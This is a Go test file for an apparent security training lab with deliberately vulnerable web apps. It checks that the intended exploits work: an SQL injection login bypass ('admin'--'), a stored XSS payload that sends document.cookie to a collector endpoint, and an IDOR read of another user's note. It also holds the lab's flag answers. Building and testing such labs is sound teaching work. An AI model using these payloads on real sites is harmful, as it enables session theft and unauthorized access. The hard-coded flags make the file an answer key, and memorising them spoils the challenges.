package server

import (
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/bcode73/SamSec-libraries/samsec-lab/internal/scenarios"
	"github.com/bcode73/SamSec-libraries/samsec-lab/internal/storage"
)

// newTestServer builds a server backed by an in-memory store and a live httptest
// server so mounted apps, redirects (resolved against the stripped path) and the
// JSON API are all exercised the way a browser would hit them.
func newTestServer(t *testing.T) (*httptest.Server, *http.Client) {
	t.Helper()
	store, err := storage.NewJSONStore(t.TempDir())
	if err != nil {
		t.Fatalf("store: %v", err)
	}
	reg := scenarios.NewRegistry()
	ts := httptest.NewServer(New(reg, store, nil, nil).Handler())
	t.Cleanup(ts.Close)
	jar, _ := cookiejar.New(nil)
	return ts, &http.Client{Jar: jar}
}

func getBody(t *testing.T, c *http.Client, url string) string {
	t.Helper()
	res, err := c.Get(url)
	if err != nil {
		t.Fatalf("GET %s: %v", url, err)
	}
	defer res.Body.Close()
	b, _ := io.ReadAll(res.Body)
	return string(b)
}

func postForm(t *testing.T, c *http.Client, dest string, form url.Values) string {
	t.Helper()
	res, err := c.PostForm(dest, form)
	if err != nil {
		t.Fatalf("POST %s: %v", dest, err)
	}
	defer res.Body.Close()
	b, _ := io.ReadAll(res.Body)
	return string(b)
}

func TestWebTrackIsLiveWithThreeApps(t *testing.T) {
	ts, c := newTestServer(t)
	body := getBody(t, c, ts.URL+"/api/tracks/web")
	for _, want := range []string{`"web-xss"`, `"web-sqli"`, `"web-idor"`, `"status": "live"`} {
		// status may be rendered without a space depending on encoder; check both.
		if !strings.Contains(body, want) && !strings.Contains(body, strings.ReplaceAll(want, ": ", ":")) {
			t.Errorf("track listing missing %q\n%s", want, body)
		}
	}
}

func TestSQLiLoginBypassLeaksFlag(t *testing.T) {
	ts, c := newTestServer(t)
	// admin'-- closes the username string and comments out the password check.
	postForm(t, c, ts.URL+"/apps/web-sqli/login", url.Values{
		"username": {"admin'--"}, "password": {"anything"},
	})
	dash := getBody(t, c, ts.URL+"/apps/web-sqli/dashboard")
	if !strings.Contains(dash, "FLAG{sql1_l0gin_byp4ss_un10n}") {
		t.Fatalf("admin dashboard did not leak the flag:\n%s", dash)
	}
	// A legitimate staff login must NOT see the admin service token.
	jar2, _ := cookiejar.New(nil)
	c2 := &http.Client{Jar: jar2}
	postForm(t, c2, ts.URL+"/apps/web-sqli/login", url.Values{
		"username": {"alice"}, "password": {"autumn2019"},
	})
	if staff := getBody(t, c2, ts.URL+"/apps/web-sqli/dashboard"); strings.Contains(staff, "FLAG{") {
		t.Fatalf("staff dashboard unexpectedly leaked a flag:\n%s", staff)
	}
}

func TestStoredXSSAdminBotLeaksCookie(t *testing.T) {
	ts, c := newTestServer(t)
	// Seed notes are #1 and #2, so a fresh post lands at #3.
	postForm(t, c, ts.URL+"/apps/web-xss/notes", url.Values{
		"title": {"pwn"},
		"body":  {"<script>new Image().src='collect?c='+document.cookie</script>"},
	})
	postForm(t, c, ts.URL+"/apps/web-xss/review/3", url.Values{})
	col := getBody(t, c, ts.URL+"/apps/web-xss/collect")
	if !strings.Contains(col, "FLAG{st0r3d_xss_c00k13_th13f}") {
		t.Fatalf("collector did not capture the admin cookie:\n%s", col)
	}

	// A benign note must not exfiltrate anything.
	postForm(t, c, ts.URL+"/apps/web-xss/notes", url.Values{"title": {"hi"}, "body": {"just text"}})
	postForm(t, c, ts.URL+"/apps/web-xss/review/4", url.Values{})
	col = getBody(t, c, ts.URL+"/apps/web-xss/collect")
	if strings.Contains(col, "note #4 → script ran") {
		t.Fatalf("benign note was wrongly treated as an exploit:\n%s", col)
	}
}

func TestIDORReadsOtherUsersNote(t *testing.T) {
	ts, c := newTestServer(t)
	// Your own notes list must not contain the admin note's flag.
	if mine := getBody(t, c, ts.URL+"/apps/web-idor/"); strings.Contains(mine, "FLAG{") {
		t.Fatalf("own notes list should not show the flag:\n%s", mine)
	}
	// But walking the id to the admin's note returns it with no ownership check.
	note := getBody(t, c, ts.URL+"/apps/web-idor/note/1")
	if !strings.Contains(note, "FLAG{id0r_br0k3n_0bj3ct_l3v3l_auth}") {
		t.Fatalf("note/1 did not leak the admin flag:\n%s", note)
	}
}

func TestFlagCaptureSolvesWebLevels(t *testing.T) {
	ts, c := newTestServer(t)
	cases := map[string]string{
		"web-xss":  "FLAG{st0r3d_xss_c00k13_th13f}",
		"web-sqli": "FLAG{sql1_l0gin_byp4ss_un10n}",
		"web-idor": "FLAG{id0r_br0k3n_0bj3ct_l3v3l_auth}",
	}
	for id, flag := range cases {
		resp, err := c.Post(ts.URL+"/api/levels/"+id+"/flag", "application/json",
			strings.NewReader(`{"flag":"`+flag+`"}`))
		if err != nil {
			t.Fatalf("capture %s: %v", id, err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if !strings.Contains(string(b), `"correct":true`) {
			t.Errorf("flag for %s not accepted: %s", id, b)
		}
	}
}

func TestAppResetClearsState(t *testing.T) {
	ts, c := newTestServer(t)
	postForm(t, c, ts.URL+"/apps/web-xss/notes", url.Values{"title": {"x"}, "body": {"temp"}})
	if before := getBody(t, c, ts.URL+"/apps/web-xss/"); !strings.Contains(before, "temp") {
		t.Fatal("posted note not visible before reset")
	}
	resp, err := c.Post(ts.URL+"/api/apps/web-xss/reset", "application/json", nil)
	if err != nil {
		t.Fatalf("reset: %v", err)
	}
	resp.Body.Close()
	if after := getBody(t, c, ts.URL+"/apps/web-xss/"); strings.Contains(after, "temp") {
		t.Fatal("note still present after reset")
	}
}
